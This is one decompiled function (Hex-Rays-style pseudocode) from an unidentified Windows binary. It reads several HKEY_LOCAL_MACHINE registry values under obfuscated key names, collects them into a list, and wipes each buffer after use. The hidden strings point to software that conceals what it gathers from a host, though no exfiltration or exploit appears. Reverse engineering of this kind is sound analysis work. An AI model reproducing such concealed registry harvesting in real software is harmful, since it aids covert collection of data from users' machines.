_DWORD *sub_1025D7E0()
{
  _DWORD *v0; // ebx
  _DWORD *v1; // edi
  wchar_t *v2; // eax
  wchar_t *v3; // esi
  char *v4; // ecx
  __int16 v5; // ax
  wchar_t *v6; // esi
  wchar_t *v7; // ecx
  __int16 v8; // ax
  wchar_t *v9; // esi
  wchar_t *v10; // ecx
  __int16 v11; // ax
  wchar_t *v12; // esi
  wchar_t *v13; // ecx
  __int16 v14; // ax
  int v15; // eax
  _DWORD *v16; // esi
  unsigned int v17; // ebx
  void *Block; // [esp+0h] [ebp-8h]
  _DWORD *v20; // [esp+4h] [ebp-4h]

  if ( byte_103D7430 != 0 )
    sub_1023D330(0, (int)"x", aJloyUjVdzxhezc);
  v0 = sub_10254B30();
  Block = v0;
  v1 = malloc(0x10u);
  if ( sub_10235970(v1) == 0 )
    return v1;
  sub_1025D340((int)v1, v0, 0, aFYZLgX_5, aXz, 6);
  sub_1025D340((int)v1, v0, 1, aFYZLgX_6, "HdzdeZimihzh", 10);
  sub_1025D340((int)v1, v0, 1, aFYZLgX_7, "hdzdeZimihzh", 10);
  sub_1025D340((int)v1, v0, 2, aFYZLgX_8, "Nfuclxy`tc\\hh{N}g", 10);
  v2 = (wchar_t *)sub_10255AF0(aB8atLk, aFYZLgX_9, HKEY_LOCAL_MACHINE);
  v3 = v2;
  if ( v2 != nullptr )
  {
    sub_1025DAB0((int)v1, v2, 10);
    v4 = (char *)v3;
    do
    {
      v5 = *(_WORD *)v4;
      v4 += 2;
    }
    while ( v5 != 0 );
    memset(v3, 0, 2 * ((v4 - (char *)(v3 + 1)) >> 1));
    free(v3);
  }
  v6 = (wchar_t *)sub_10255AF0("B:-8YibYwxzIh}zde5HdzdeZimihzh", aFYZLgX_9, HKEY_LOCAL_MACHINE);
  sub_1025DAB0((int)v1, v6, 10);
  if ( v6 != nullptr )
  {
    v7 = v6;
    do
      v8 = *v7++;
    while ( v8 != 0 );
    memset(v6, 0, 2 * (v7 - (v6 + 1)));
    free(v6);
  }
  v9 = (wchar_t *)sub_10255AF0(aB8knUhzhLolWLv, aFYZLgX_9, HKEY_LOCAL_MACHINE);
  sub_1025DAB0((int)v1, v9, 10);
  if ( v9 != nullptr )
  {
    v10 = v9;
    do
      v11 = *v10++;
    while ( v11 != 0 );
    memset(v9, 0, 2 * (v10 - (v9 + 1)));
    free(v9);
  }
  v12 = (wchar_t *)sub_10255AF0(aB8zvlewoHYhraH, aFYZLgX_9, HKEY_LOCAL_MACHINE);
  sub_1025DAB0((int)v1, v12, 10);
  if ( v12 != nullptr )
  {
    v13 = v12;
    do
      v14 = *v13++;
    while ( v14 != 0 );
    memset(v12, 0, 2 * (v13 - (v12 + 1)));
    free(v12);
  }
  sub_1025D340((int)v1, v0, 1, aFYZLgX_10, nullptr, 7);
  sub_1025D340((int)v1, v0, 1, aFYZLgX_11, "Hdzde", 7);
  sub_1025D340((int)v1, v0, 1, aFYZLgX_12, nullptr, 8);
  v15 = sub_1025EF90();
  v16 = (_DWORD *)v15;
  if ( v15 != 0 && *(_DWORD *)(v15 + 4) != 0 )
  {
    v17 = 0;
    do
    {
      if ( *(_DWORD *)(*v16 + 4 * v17) != 0 )
      {
        v20 = calloc(0x14u, 1u);
        if ( v20 != nullptr )
        {
          *v20 = _wcsdup(*(const wchar_t **)(*v16 + 4 * v17));
          v20[4] = 9;
          sub_102353C0((int)v1, (int)v20);
        }
      }
      ++v17;
    }
    while ( v17 < v16[1] );
    sub_10235710((int)v16, 1);
    goto LABEL_29;
  }
  sub_10235710(v15, 1);
  if ( v16 != nullptr )
LABEL_29:
    free(v16);
  sub_10235710((int)Block, 1);
  if ( Block != nullptr )
    free(Block);
  return v1;
}
